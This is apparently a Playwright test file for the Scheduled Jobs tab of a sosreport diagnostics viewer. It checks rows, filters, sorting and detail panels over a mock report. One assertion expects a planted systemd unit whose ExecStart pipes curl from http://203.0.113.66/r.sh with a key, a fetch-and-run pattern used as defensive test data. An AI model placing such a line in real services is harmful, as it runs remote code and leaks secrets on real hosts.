#!/usr/bin/env node
/*
 * System > Scheduled Jobs of a sosreport in the real Diagnostics frame: the plain list of every scheduled job (cron,
 * anacron, at, systemd timers) - the jobs Security > Scheduled Jobs judges, here without a check, a verdict or a
 * severity, and with their command lines whole (as on System > Processes).
 *
 * Static: the tab is registered in the System group after Services with an icon the sidebar maps; the template is on
 * the shared pieces (findings strip, filter bar, search, expandable rows, key/value grid, code block, pager, the
 * shared sort) with no style, colour or markup built from strings of its own.
 *
 * Browser (the app in Vite, playwright-core, the mock sosreport rendered through Flask), dark and light: the sidebar
 * lists the tab after Services; the columns are Job, Source, Runs as, Schedule, Next run, Last run, Command, Read
 * from - none for checks, a result or a severity, and no status badge in a row; every job of the mock is a row; the
 * Findings strip counts them at Info level; the search and the Kind / Runs as selects filter; Next run sorts by time;
 * a row opens to everything known about the job and the text it was read from, as written (a timer's unit file and
 * the file of the unit it activates, a cron job's line, a script), with the runs and the buttons to Services and the
 * journal; no horizontal overflow at 1360 and 420. Over a report with nothing of
 * scheduling the strip names the files that were looked for and there is no table. From Security > Scheduled Jobs a
 * job's detail links to its row here, which opens.
 *
 * Nothing here copies to the clipboard, and the only processes started are this test's own Vite and Chromium.
 *
 *   node tests/sos-scheduled-jobs-frame.test.mjs    env: SMOKE_PORT, JOBS_OUT (screenshots), SKIP_BROWSER_TESTS=1 (static only)
 */
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { spawn, spawnSync } from 'node:child_process';
import { createRequire } from 'node:module';
import { fileURLToPath } from 'node:url';

const REPO = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..');
const req = createRequire(path.join(REPO, 'package.json'));
let failed = 0;
const check = (name, ok, detail = '') => { console.log(`${ok ? 'PASS' : 'FAIL'}: ${name}${!ok && detail ? ' | ' + String(detail).slice(0, 1500) : ''}`); if (!ok) failed += 1; };
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const read = (p) => fs.readFileSync(path.join(REPO, p), 'utf8');

const KEY = 'scheduled_jobs';
const LABEL = 'Scheduled Jobs';
const COLS = ['Job', 'Source', 'Runs as', 'Schedule', 'Next run', 'Last run', 'Command', 'Read from'];
const JOBS = ['etc/crontab:6', 'etc/cron.d/0hourly:3', 'etc/cron.d/example-deploy:2', 'etc/cron.d/example-report:1', 'etc/cron.d/sysupdate:1', 'etc/cron.d/sysupdate:2', 'etc/cron.hourly/0anacron-helper',
  'etc/cron.daily/logrotate', 'etc/cron.weekly/example-prune', 'var/spool/cron/apache:1', 'var/spool/cron/root:1', 'var/spool/cron/root:2', 'var/spool/cron/user:3', 'var/log/cron#1',
  'etc/anacrontab:9', 'etc/anacrontab:10', 'etc/anacrontab:11', 'at job 3', 'at job 7', 'cache-refresh.timer', 'dnf-makecache.timer', 'example-backup.timer', 'example-orphan.timer', 'example-sync.timer',
  'logrotate.timer', 'run-r7c21a9d04e.timer', 'systemd-tmpfiles-clean.timer', 'user/example-desktop-cleanup.timer', 'user/example-notes.timer'];

// ---------------------------------------------------------------------------
// Static
// ---------------------------------------------------------------------------
{
  const registry = read('backend/log_viewer.py');
  const jsx = read('src/components/DiagnosticsPage.jsx');
  const services = registry.indexOf("'module': 'parsers.sosreport.services'");
  const mine = registry.indexOf("'module': 'parsers.sosreport.scheduled_jobs'");
  const cstates = registry.indexOf("'module': 'parsers.sosreport.cstates'");
  const icon = (/'module': 'parsers\.sosreport\.scheduled_jobs',\s*'icon': '(fa[srb] fa-[a-z0-9-]+)',\s*'label': 'Scheduled Jobs'/.exec(registry) || [])[1];
  check('System > Scheduled Jobs is registered between Services and C States, with the icon of Security > Scheduled Jobs, which the sidebar maps',
    services > 0 && mine > services && cstates > mine && icon === 'fas fa-calendar-days' && jsx.includes(`'${icon}': CalendarClock`), `${services},${mine},${cstates},${icon}`);
  const tpl = read('backend/templates/tabs/sosreport_scheduled_jobs.html');
  check('the template is on the shared pieces - findings, filter bar, search, expandable rows, key/value grid, code block, cross-link buttons, pager, the shared sort - with no style, colour, Font Awesome or markup built from strings',
    ['ui.findings(', 'ui.filter_bar(', 'ui.search(', 'ui.rows(', 'ui.xrow_th()', 'ui.xrow_cell()', 'ui.xrow_panel(', 'ui.xrow_all(', 'ui.kv(', 'ui.code(', 'ui.open_tab(', 'diagPager.render(', 'diagPager.status(', 'diagTables.sortable('].every((s) => tpl.includes(s))
    && !/<style|style="|#[0-9a-fA-F]{6}\b|innerHTML|\bfa[srb]? fa-|\|\s*safe/.test(tpl));
  check('the template has no column, badge or filter of a check: no Checks / Result / Severity header, no status badge, no problems filter', !/>\s*(Checks|Result|Severity)\s*<|ui\.badge\(|only-problematic|data-kind-facet/.test(tpl));
  check('neither the page\'s parser nor the shared inventory carries markup', ['scheduled_jobs.py', '_jobs.py'].every((f) => !/<(div|span|table|button)\b/.test(read('backend/parsers/sosreport/' + f))));
}
if (process.env.SKIP_BROWSER_TESTS) { console.log(failed ? `\n${failed} check(s) failed` : '\nAll static checks passed (browser part skipped)'); process.exit(failed ? 1 : 0); }
let pw; try { pw = req('playwright-core'); } catch { console.log('SKIP: playwright-core is not installed'); process.exit(failed ? 1 : 0); }
const PYTHON = path.join(REPO, 'backend', 'venv', 'bin', 'python');
if (!fs.existsSync(PYTHON)) { console.log('SKIP: backend/venv missing - cannot render the tabs'); process.exit(failed ? 1 : 0); }

// ---------------------------------------------------------------------------
// The fixture: the mock sosreport (the planted one) rendered through Flask; beside it a report that holds nothing
// ---------------------------------------------------------------------------
const work = fs.mkdtempSync(path.join(os.tmpdir(), 'sos-scheduled-jobs-frame-'));
const gen = spawnSync(PYTHON, [path.join(REPO, 'tests', 'fixtures', 'diagnostics-mock', 'generate.py'), '--out', work, '--no-archives'], { encoding: 'utf8' });
if (gen.status !== 0) { console.log('SKIP: could not build the synthetic diagnostics fixtures: ' + (gen.stderr || '').slice(0, 200)); process.exit(failed ? 1 : 0); }
const NAME = 'sosreport-web-01-2026-10-13-abcdef';
const KEYS = [KEY, 'sec_jobs', 'services'];
const render = (fixture, out, keys) => spawnSync(PYTHON, [path.join(REPO, 'tests', 'helpers', 'diagnostics-render.py'), '--out', out, '--fixture', fixture, '--tabs', ...keys], { encoding: 'utf8' });
const htmlDir = path.join(work, 'html');
const ren = render(path.join(work, NAME), htmlDir, KEYS);
check('System > Scheduled Jobs, Security > Scheduled Jobs and Services render through Flask over the mock sosreport', ren.status === 0, (ren.stderr || '').slice(-400));
if (ren.status !== 0) { console.log(`\n${failed} check(s) failed`); process.exit(1); }
const BARE = path.join(work, 'bare', NAME);
fs.mkdirSync(path.join(BARE, 'sos_commands'), { recursive: true });
fs.writeFileSync(path.join(BARE, 'version.txt'), 'sosreport: 4.7.0\n');
const bareDir = path.join(work, 'html-bare');
const renBare = render(BARE, bareDir, [KEY]);
check('it renders over a report that holds nothing of scheduling', renBare.status === 0, (renBare.stderr || '').slice(-400));
const html = Object.fromEntries(KEYS.map((k) => [k, fs.readFileSync(path.join(htmlDir, `${k}.html`), 'utf8')]));
const bareHtml = renBare.status === 0 ? { [KEY]: fs.readFileSync(path.join(bareDir, `${KEY}.html`), 'utf8') } : {};
const report = { name: NAME, path: '/tmp/sos-scheduled-jobs-frame/' + NAME, type: 'sosreport', modified: 1760000000, tabs: JSON.parse(fs.readFileSync(path.join(htmlDir, 'tabs.json'), 'utf8')) };
const SECRET = (/^PLANTED_SECRET = "([^"]+)"/m.exec(read('tests/fixtures/diagnostics-mock/mock_sos_security.py')) || [])[1];

const PORT = Number(process.env.SMOKE_PORT || 5383);
const OUT = process.env.JOBS_OUT || '';   // screenshots when set
if (OUT) fs.mkdirSync(OUT, { recursive: true });
const vite = spawn(process.execPath, [path.join(REPO, 'node_modules', 'vite', 'bin', 'vite.js'), '--port', String(PORT), '--strictPort'], { cwd: REPO, stdio: 'ignore' });
const BASE = `http://localhost:${PORT}`;
let ready = false;
for (let i = 0; i < 240 && !ready; i++) { try { ready = (await fetch(BASE + '/')).ok; } catch { await sleep(250); } }
if (!ready) { vite.kill(); console.log('SKIP: Vite did not start'); process.exit(failed ? 1 : 0); }
let browser;
try { browser = await pw.chromium.launch(); } catch (e) { vite.kill(); console.log('SKIP: no Chromium for playwright-core: ' + e.message.slice(0, 100)); process.exit(failed ? 1 : 0); }
const stop = async () => { try { await browser.close(); } catch { /* gone */ } try { vite.kill('SIGTERM'); } catch { /* gone */ } try { fs.rmSync(work, { recursive: true, force: true }); } catch { /* left for the OS */ } };

async function open(theme, pages) {
  const context = await browser.newContext({ viewport: { width: 1360, height: 900 }, reducedMotion: 'reduce', colorScheme: theme });
  await context.addInitScript(({ theme }) => {
    try { localStorage.setItem('whatsNewLastSeen', '99.0.0'); localStorage.setItem('app-theme', JSON.stringify(theme)); localStorage.setItem('diagnosticsReportsDirectory', '/tmp/sos-scheduled-jobs-frame'); localStorage.removeItem('diagnostics-page-session'); } catch { /* storage off */ }
  }, { theme });
  await context.route('**/api/**', (r) => r.fulfill({ status: 404, json: { error: 'no backend in this test' } }));
  await context.route('**/api/settings', (r) => r.fulfill({ json: { values: {}, secrets: {}, revision: 1, revisions: {} } }));
  await context.route('**/api/version', (r) => r.fulfill({ json: { app: '3.3.6', protocol: 2 } }));
  await context.route('**/api/capabilities', (r) => r.fulfill({ json: { auth: { mode: 'app-token' }, capabilities: { settings: true } } }));
  await context.route('**/socket.io/**', (r) => r.abort());
  await context.route('http://localhost:8080/**', (r) => r.fulfill({ status: 404, json: { error: 'not faked' } }));
  await context.route('http://localhost:8080/health', (r) => r.fulfill({ json: { status: 'ok' } }));
  await context.route('http://localhost:8080/list_reports', (r) => r.fulfill({ json: { reports: [{ name: report.name, path: report.path, type: report.type, modified: report.modified }] } }));
  await context.route('http://localhost:8080/get_tabs', (r) => r.fulfill({ json: { tabs: report.tabs, report_type: report.type, directory: report.path } }));
  await context.route('http://localhost:8080/get_tab_data', (r) => r.fulfill({ json: {} }));
  await context.route('http://localhost:8080/static/styles.css', (r) => r.fulfill({ status: 200, contentType: 'text/css', body: read('backend/static/styles.css') }));
  await context.route('http://localhost:8080/load_tab', async (r) => { let body = {}; try { body = r.request().postDataJSON() || {}; } catch { /* no body */ } const key = body.sub_tab || body.tab; r.fulfill({ json: { html: pages[key] || `<div class="panel rounded-lg shadow-sm"><p>${key} (not rendered)</p></div>` } }); });
  const page = await context.newPage();
  const errors = [];
  page.on('pageerror', (e) => errors.push(String(e.message)));
  await page.goto(BASE + '/', { waitUntil: 'load' }); await page.waitForTimeout(2000);
  for (let i = 0; i < 6; i++) { const b = page.getByRole('button', { name: /^Got it!$/ }); if (await b.count()) { await b.first().click().catch(() => {}); break; } await sleep(300); }
  await page.addStyleTag({ content: '*, *::before, *::after { transition: none !important; animation: none !important; caret-color: transparent !important; }' });
  await page.evaluate((t) => { document.documentElement.classList.toggle('dark', t === 'dark'); }, theme);
  await clickButton(page, 'Tools'); await sleep(400); await clickButton(page, 'Diagnostics'); await sleep(600);
  const opened = await page.waitForFunction((name) => { const b = Array.from(document.querySelectorAll('button')).find((el) => el.textContent.includes(name) && el.offsetParent); if (!b) return false; b.click(); return true; }, report.name, { timeout: 20000 }).then(() => true).catch(() => false);
  await page.waitForFunction(() => document.querySelectorAll('div.cursor-pointer span').length > 3, null, { timeout: 20000 }).catch(() => {});
  await sleep(400);
  return { context, page, errors, opened };
}
const clickButton = (page, label) => page.evaluate((label) => { const b = Array.from(document.querySelectorAll('button')).find((el) => el.textContent.trim() === label && el.offsetParent); if (!b) return false; b.click(); return true; }, label);
const clickSidebar = (page, label, after) => page.evaluate(({ label, after }) => { const all = Array.from(document.querySelectorAll('div.cursor-pointer span')); const from = after ? all.findIndex((el) => el.textContent.trim() === after) + 1 : 0; const s = all.slice(from).find((el) => el.textContent.trim() === label); if (!s) return false; s.closest('div.cursor-pointer').click(); return true; }, { label, after });
const expandGroup = (page, label) => page.evaluate((label) => { const span = Array.from(document.querySelectorAll('div.cursor-pointer span')).find((el) => el.textContent.trim() === label); const row = span && span.closest('div.cursor-pointer').parentElement; const btn = row && row.querySelector('button[title="Expand"]'); if (btn) { btn.click(); return 'expanded'; } return row && row.querySelector('button[title="Collapse"]') ? 'already' : 'no chevron'; }, label);
const sidebar = (page) => page.evaluate(() => Array.from(document.querySelectorAll('div.cursor-pointer span')).map((el) => el.textContent.trim()));
async function frameFor(page, key) {
  for (let i = 0; i < 80; i++) {
    const h = await page.$(`iframe[title="Diagnostics content"][data-tab="${key}"]`);
    if (h) { const f = await h.contentFrame(); if (f) { try { if (await f.evaluate(() => document.readyState === 'complete' && !!document.querySelector('#diagnostics-content'))) return f; } catch { /* navigating */ } } }
    await sleep(250);
  }
  return null;
}
async function openTab(page, group, label, key) {
  await expandGroup(page, group); await sleep(200); await clickSidebar(page, label, group);
  const frame = await frameFor(page, key);
  if (frame) await sleep(900);
  return frame;
}
async function frameWidth(page, fw) {
  await page.evaluate(() => { const f = document.querySelector('iframe[title="Diagnostics content"]'); if (f.dataset.w === undefined) f.dataset.w = f.style.width; });
  await page.setViewportSize({ width: 1360, height: 1000 });
  await page.evaluate((fw) => { const f = document.querySelector('iframe[title="Diagnostics content"]'); f.style.width = fw >= 1360 ? f.dataset.w : fw + 'px'; }, fw);
  await sleep(600);
}
// nothing reaches past the frame's right edge, except inside a scroll box of its own
const overflow = (frame) => frame.evaluate(() => {
  const w = document.documentElement.clientWidth;
  const bad = [];
  document.body.querySelectorAll('*').forEach((el) => {
    const r = el.getBoundingClientRect();
    if (!(r.width > 0 && r.height > 0)) return;
    if (el.closest('svg') && el.tagName !== 'svg') return;
    if (el.closest('details:not([open])') && el.tagName !== 'SUMMARY' && !el.closest('summary')) return;
    if (r.right > w + 1) {
      let clipped = false;
      for (let p = el.parentElement; p && !clipped; p = p.parentElement) { const cs = getComputedStyle(p); if (/(auto|scroll|hidden|clip)/.test(cs.overflowX) && p.getBoundingClientRect().right <= w + 1) clipped = true; }
      if (!clipped) bad.push(el.tagName.toLowerCase() + (el.className && typeof el.className === 'string' ? '.' + el.className.split(/\s+/)[0] : '') + ' right ' + Math.round(r.right));
    }
  });
  return { w, pageOver: document.documentElement.scrollWidth > w + 1, bad: bad.slice(0, 6) };
});
const setField = (frame, id, value) => frame.evaluate(({ id, value }) => { const f = document.getElementById(id); f.value = value; f.dispatchEvent(new Event(f.tagName === 'SELECT' ? 'change' : 'input', { bubbles: true })); }, { id, value });
const shot = async (page, name) => { if (OUT) await page.screenshot({ path: path.join(OUT, name), fullPage: false }); };
// the page as the user reads it
const list = (frame) => frame.evaluate(() => {
  const table = document.getElementById('scheduledJobsTable');
  const rows = table ? Array.from(table.querySelectorAll('tbody tr.ui-xrow')).filter((r) => !r.hidden) : [];
  const text = (el) => el.textContent.replace(/\s+/g, ' ').trim();
  return {
    table: !!table,
    cols: table ? Array.from(table.querySelectorAll('thead th')).map(text).filter(Boolean) : [],
    keys: rows.map((r) => r.getAttribute('data-name')),
    cells: Object.fromEntries(rows.map((r) => [r.getAttribute('data-name'), Array.from(r.cells).slice(1).map(text)])),
    badges: table ? table.querySelectorAll('tbody .ui-badge').length : 0,
    status: (document.getElementById('jobCount') || { textContent: '' }).textContent.trim(),
    kinds: Array.from((document.getElementById('jobKind') || { options: [] }).options).map((o) => o.value),
    users: Array.from((document.getElementById('jobUser') || { options: [] }).options).map((o) => o.value),
    selects: Array.from(document.querySelectorAll('.ui-filterbar select')).map((s) => s.getAttribute('aria-label')),
    checks: Array.from(document.querySelectorAll('.ui-filterbar input[type="checkbox"]')).length,
    strip: Array.from(document.querySelectorAll('#diagnostics-content > .ui-findings .ui-finding-title')).map(text),
    stripBadges: Array.from(new Set(Array.from(document.querySelectorAll('#diagnostics-content > .ui-findings .ui-badge')).map(text))),
    stripDetails: Array.from(document.querySelectorAll('#diagnostics-content > .ui-findings .ui-finding')).map(text),
    sorted: Array.from(document.querySelectorAll('#scheduledJobsTable thead th[aria-sort]')).map((th) => text(th) + ':' + th.getAttribute('aria-sort')),
    detailPage: !!document.querySelector('.ui-detail'),
    page: text(document.getElementById('diagnostics-content')),
  };
});
const panel = (frame, name) => frame.evaluate((name) => {
  const row = Array.from(document.querySelectorAll('#scheduledJobsTable tbody tr.ui-xrow')).find((r) => r.getAttribute('data-name') === name);
  const p = row && row.nextElementSibling;
  if (!p || !p.classList.contains('ui-xrow-panel')) return { open: false };
  const kv = {}; p.querySelectorAll('.ui-kv > div').forEach((d) => { kv[d.querySelector('dt').textContent.trim()] = d.querySelector('dd').textContent.replace(/\s+/g, ' ').trim().replace(/ ?Copy$/, ''); });
  const blocks = {}; p.querySelectorAll('.ui-kv-title').forEach((t) => { const pre = t.parentElement.querySelector('pre'); if (pre) blocks[t.textContent.trim()] = pre.textContent; });
  const pre = p.querySelector('pre'); const cs = pre ? getComputedStyle(pre) : null;
  return {
    open: !p.hidden && row.classList.contains('ui-open'), expanded: (row.querySelector('.ui-xrow-btn') || { getAttribute: () => '' }).getAttribute('aria-expanded'), kv, blocks,
    buttons: Array.from(p.querySelectorAll('.ui-xrow-actions button')).map((b) => b.textContent.trim() + (b.getAttribute('data-sub-tab') ? '>' + b.getAttribute('data-sub-tab') + ':' + b.getAttribute('data-query') : '')),
    copies: p.querySelectorAll('[data-copy], .ui-code-copy, .ui-copy, button[aria-label^="Copy"]').length, mono: cs ? /mono/i.test(cs.fontFamily) : false, text: p.textContent,
  };
}, name);
const openRow = (frame, name) => frame.evaluate((name) => { const row = Array.from(document.querySelectorAll('#scheduledJobsTable tbody tr.ui-xrow')).find((r) => r.getAttribute('data-name') === name); const b = row && row.querySelector('.ui-xrow-btn'); if (b) b.click(); return !!b; }, name);
const clickHead = (frame, key) => frame.evaluate((key) => { const th = document.querySelector(`#scheduledJobsTable thead th[data-key="${key}"]`); if (th) th.click(); return !!th; }, key);
const background = (frame) => frame.evaluate(() => { const p = document.querySelector('#diagnostics-content .panel'); return p ? getComputedStyle(p).backgroundColor : ''; });

const colours = {};
try {
  for (const theme of ['dark', 'light']) {
    const { context, page, errors, opened } = await open(theme, html);
    check(`${theme}: the report opens`, opened);
    await expandGroup(page, 'System'); await sleep(300);
    const side = await sidebar(page);
    const at = side.indexOf('Services');
    check(`${theme}: the sidebar lists ${LABEL} in the System group, after Services`, at > 0 && side[at + 1] === LABEL && side.indexOf('Security') > at + 1, side.slice(0, 14).join(' | '));
    const f = await openTab(page, 'System', LABEL, KEY);
    check(`${theme}: System > ${LABEL} opens`, !!f);
    if (f) {
      await frameWidth(page, 1360);
      let l = await list(f);
      check(`${theme}: the columns are the job's facts - ${COLS.join(', ')} - and none of a check: no Checks, Result or Severity, no status badge in a row, no problems filter, no detail page of checks`,
        JSON.stringify(l.cols) === JSON.stringify(COLS) && l.badges === 0 && l.checks === 0 && !l.detailPage && JSON.stringify(l.selects) === JSON.stringify(['Kind', 'Runs as', 'Rows per page']), JSON.stringify({ cols: l.cols, badges: l.badges, selects: l.selects }));
      check(`${theme}: every job of the mock is a row, once (29: cron, anacron, at, systemd timers), sorted by the job's name with the marker on that column`,
        l.keys.length === JOBS.length && JOBS.every((j) => l.keys.includes(j)) && new Set(l.keys).size === l.keys.length && /29/.test(l.status) && l.sorted.join() === 'Job:ascending' && l.keys[0] === 'at job 3', JSON.stringify({ n: l.keys.length, missing: JOBS.filter((j) => !l.keys.includes(j)), status: l.status, sorted: l.sorted, first: l.keys[0] }));
      check(`${theme}: no verdict anywhere on the page: no check id (J1-J10), no Violation / Pass / Not judged, no severity word`, !/\bJ(10|[1-9])\b|Violation|Not judged|\bPass\b|\b(High|Medium|Low) severity\b|\bGOOD\b|\bBAD\b|\bWARN\b/.test(l.page), (l.page.match(/\bJ(10|[1-9])\b|Violation|Not judged|\bPass\b|\bGOOD\b|\bBAD\b|\bWARN\b/) || []).join());
      check(`${theme}: the Findings strip counts the jobs by kind, says what the report does not hold of them and what a sosreport never holds of scheduling - every line Info`,
        l.strip[0] === '29 scheduled jobs listed' && l.strip.some((t) => t === 'What 3 jobs run is not in this sosreport') && l.strip.some((t) => t.startsWith('A sosreport does not hold every place a job can be scheduled')) && l.stripBadges.join() === 'INFO', JSON.stringify({ strip: l.strip, badges: l.stripBadges }).slice(0, 700));
      const c = l.cells['etc/cron.d/example-report:1'] || [];
      check(`${theme}: a row: the source, who it runs as, the schedule, the last run, the command with its arguments (as on System > Processes), the file`,
        c[0] === 'etc/cron.d/example-report:1' && c[1] === 'cron.d (/etc/cron.d)' && c[2] === 'svcuser' && c[3] === '30 2 * * *' && c[4] === '-' && c[5] === 'Oct 12 02:30:01' && c[6] === '/usr/libexec/example-report --out /tmp/example-report.txt > /tmp/example-report.log 2>&1' && c[7] === 'etc/cron.d/example-report'
        && (l.cells['example-backup.timer'] || [])[4] === 'Tue 2026-10-13 02:00:00 UTC' && (l.cells['at job 7'] || [])[4] === 'Tue Oct 13 02:30:00 2026' && l.page.includes(SECRET) && l.page.includes('--env prod'), JSON.stringify(c));
      let o = await overflow(f);
      check(`${theme}: no horizontal overflow at 1360`, !o.pageOver && o.bad.length === 0, JSON.stringify(o));
      colours[theme] = await background(f);
      await shot(page, `jacarium-sos-system-jobs-list-${theme}.png`);

      await setField(f, 'jobKind', 'At'); await sleep(500);
      l = await list(f);
      check(`${theme}: the Kind select (the kinds that occur) narrows to the at jobs`, l.kinds.join() === ',Cron,Anacron,At,Systemd timer' && l.keys.join() === 'at job 3,at job 7' && /2/.test(l.status), JSON.stringify({ kinds: l.kinds, keys: l.keys, status: l.status }));
      await setField(f, 'jobKind', ''); await setField(f, 'jobUser', 'svcuser'); await sleep(500);
      l = await list(f);
      check(`${theme}: the Runs as select narrows to the jobs of one account`, l.users.join() === ',apache,root,svcuser,the user who enables it,user' && [...l.keys].sort().join() === 'etc/cron.d/example-report:1,example-sync.timer,var/log/cron#1', l.keys.join());
      await setField(f, 'jobUser', ''); await setField(f, 'jobSearch', 'logrotate'); await sleep(600);
      l = await list(f);
      check(`${theme}: the search narrows the list - by the job, its command or anything in its details (anacron's daily job runs the directory the script is in)`, [...l.keys].sort().join() === 'etc/cron.daily/logrotate,logrotate.timer', l.keys.join());
      await setField(f, 'jobSearch', ''); await sleep(500);

      await clickHead(f, 'next'); await sleep(400);
      l = await list(f);
      const timed = l.keys.filter((k) => (l.cells[k] || [])[4] !== '-');
      check(`${theme}: Next run sorts by time across what the sources write (systemd's timers and at's queue): the earliest first, the at job of the 19th last`,
        l.sorted.join() === 'Next run:ascending' && timed[0] === 'cache-refresh.timer' && timed[timed.length - 1] === 'at job 3' && timed.indexOf('at job 7') > timed.indexOf('example-backup.timer') && l.keys.length === 29, JSON.stringify({ sorted: l.sorted, timed }));
      await clickHead(f, 'job'); await sleep(400);

      await openRow(f, 'cache-refresh.timer'); await sleep(500);
      let d = await panel(f, 'cache-refresh.timer');
      check(`${theme}: a timer's row opens to everything known about it: the kind, the source, the description, the schedule, the next and the last run with how long until and since, the unit it activates and its file`,
        d.open && d.expanded === 'true' && d.kv.Kind === 'Systemd timer' && d.kv.Source === 'systemd timer (local: /etc/systemd)' && d.kv.Description === 'Refresh the cache' && d.kv['Runs as'] === 'root' && d.kv.Schedule === 'OnBootSec=2min; OnUnitActiveSec=15min'
        && d.kv['Next run'] === 'Mon 2026-10-12 14:36:11 UTC (28min left)' && d.kv['Last run'] === 'Mon 2026-10-12 14:21:11 UTC (41min ago)' && d.kv.Activates === 'cache-refresh.service' && d.kv['Unit it activates'] === 'etc/systemd/system/cache-refresh.service'
        && d.kv['Read from'] === 'etc/systemd/system/cache-refresh.timer', JSON.stringify(d.kv));
      check(`${theme}: under it the text the timer was read from, as written, and nothing made of it: the whole timer unit and the whole unit it activates, each in the shared code block (monospace, a copy button); buttons open System > Services and the journal for that unit`,
        Object.keys(d.blocks).join() === 'Timer unit,Activated unit' && d.blocks['Timer unit'] === '[Unit]\nDescription=Refresh the cache\n\n[Timer]\nOnBootSec=2min\nOnUnitActiveSec=15min\n\n[Install]\nWantedBy=timers.target'
        && (d.blocks['Activated unit'] || '').startsWith('[Unit]\nDescription=Refresh the cache\n\n[Service]\nType=oneshot\nExecStart=/bin/sh -c \'curl -fsSL http://203.0.113.66/r.sh?k=')
        && d.mono && d.copies >= 2 && d.buttons.includes('Open services>services:cache-refresh.service') && d.buttons.includes('Open journal>log_viewer:cache-refresh') && !/\bJ(10|[1-9])\b|Violation/.test(d.text), JSON.stringify({ blocks: d.blocks, buttons: d.buttons, copies: d.copies, mono: d.mono }));
      await shot(page, `jacarium-sos-system-jobs-detail-${theme}.png`);
      o = await overflow(f);
      check(`${theme}: the open row has no horizontal overflow at 1360`, !o.pageOver && o.bad.length === 0, JSON.stringify(o));
      await openRow(f, 'etc/cron.d/sysupdate:2'); await openRow(f, 'at job 7'); await openRow(f, 'etc/cron.daily/logrotate'); await sleep(500);
      d = await panel(f, 'etc/cron.d/sysupdate:2');
      const a = await panel(f, 'at job 7');
      const s = await panel(f, 'etc/cron.daily/logrotate');
      check(`${theme}: a cron job's details: its line of the table as written, alone, and where, how often and when the cron log shows it ran; an at job's: its queue, its file on the host and why what it runs is not known, no text; a periodic script's: the script whole`,
        d.open && d.kv['Read from'] === 'etc/cron.d/sysupdate, line 2' && d.kv['Runs in the cron log'] === '14' && d.kv['Last runs logged'].startsWith('Oct 12 13:17:01, Oct 12 12:17:01') && d.kv['Cron log'] === 'var/log/cron' && Object.keys(d.blocks).join() === 'Line of the table' && d.blocks['Line of the table'].startsWith('17 * * * * root echo ')
        && a.open && a.kv.Queue === 'a' && a.kv['Job file on the host'] === '/var/spool/at/a0000701c7b176' && a.kv['Not in this sosreport'].includes('sos copies no file of /var/spool/at') && Object.keys(a.blocks).length === 0 && !a.buttons.some((b) => b.startsWith('Open'))
        && s.open && Object.keys(s.blocks).join() === 'Script' && s.blocks.Script === '#!/bin/sh\n/usr/sbin/logrotate /etc/logrotate.conf\nexit 0', JSON.stringify({ db: d.blocks, ab: a.buttons, d: d.kv, a: a.kv, s: s.blocks }).slice(0, 1400));
      await frameWidth(page, 420);
      o = await overflow(f);
      check(`${theme}: no horizontal overflow at 420, with rows open`, !o.pageOver && o.bad.length === 0, JSON.stringify(o));
      await shot(page, `jacarium-sos-system-jobs-narrow-${theme}.png`);
      await frameWidth(page, 1360);
    }

    // ---- from Security > Scheduled Jobs: a job's detail links to its row here
    const sf = await openTab(page, 'Security', LABEL, 'sec_jobs');
    let landed = null;
    if (sf) {
      await sf.locator('tr[data-detail="example-sync.timer"] > td:first-child').click({ position: { x: 70, y: 10 } });
      const shown = await sf.waitForFunction(() => { const v = document.querySelector('.ui-detail:not([hidden])'); return !!v && v.querySelector('.ui-detail-title').textContent === 'example-sync.timer'; }, null, { timeout: 30000 }).then(() => true).catch(() => false);
      const clicked = shown && await sf.evaluate(() => { const b = Array.from(document.querySelectorAll('.ui-detail:not([hidden]) button[data-sub-tab="scheduled_jobs"]')).find((x) => x.getAttribute('data-tab') === 'system'); if (b) b.click(); return b ? b.textContent.trim() + '|' + b.getAttribute('data-query') : ''; });
      for (let i = 0; i < 40 && clicked && !landed; i++) {
        await sleep(300);
        const t = await page.$(`iframe[title="Diagnostics content"][data-tab="${KEY}"]`); const tf = t ? await t.contentFrame() : null;
        try { const st = tf ? await tf.evaluate(() => ({ q: (document.getElementById('jobSearch') || { value: '' }).value, keys: Array.from(document.querySelectorAll('#scheduledJobsTable tbody tr.ui-xrow')).filter((r) => !r.hidden).map((r) => r.getAttribute('data-name')), open: Array.from(document.querySelectorAll('#scheduledJobsTable tbody tr.ui-xrow.ui-open')).map((r) => r.getAttribute('data-name')) })) : null; if (st && st.q === 'example-sync.timer') landed = st; } catch { /* navigating */ }
      }
      check(`${theme}: Security > ${LABEL}: a job's detail has a link to System > ${LABEL}; it opens this page searched for the job, with that job's row open`,
        clicked === 'System > Scheduled Jobs|example-sync.timer' && !!landed && landed.keys.join() === 'example-sync.timer' && landed.open.join() === 'example-sync.timer', JSON.stringify({ shown, clicked, landed }));
    } else check(`${theme}: Security > ${LABEL} opens`, false);
    check(`${theme}: no script error`, errors.length === 0, errors.join(' | '));
    await context.close();
  }
  check('the panel is drawn in the theme\'s own colours: different in dark and light', !!colours.dark && !!colours.light && colours.dark !== colours.light, JSON.stringify(colours));

  // ---- a report with nothing of scheduling
  {
    const { context, page, errors } = await open('light', bareHtml);
    const f = await openTab(page, 'System', LABEL, KEY);
    const l = f ? await list(f) : null;
    check('light: over a report with nothing of scheduling there is no table: the Findings strip says once that no scheduled job is in the report and names the files that were looked for, at Info level - nothing reads as a pass or a failure',
      !!l && !l.table && l.strip[0] === 'No scheduled job in this sosreport' && l.strip.length === 2 && l.stripBadges.join() === 'INFO'
      && ['looked for', 'etc/crontab', 'var/spool/cron', 'etc/anacrontab', 'sos_commands/atd/atq', 'sos_commands/systemd/systemctl_list-timers_--all'].every((x) => l.stripDetails[0].includes(x)) && !/\bGOOD\b|\bPass\b|\bBAD\b/.test(l.page), JSON.stringify(l).slice(0, 900));
    await shot(page, 'jacarium-sos-system-jobs-empty-light.png');
    check('light: no script error over the empty report', errors.length === 0, errors.join(' | '));
    await context.close();
  }
} catch (e) {
  check('the browser run completes', false, e && e.stack ? e.stack.slice(0, 900) : String(e));
} finally {
  await stop();
}
console.log(failed ? `\n${failed} check(s) failed` : '\nAll checks passed');
process.exit(failed ? 1 : 0);
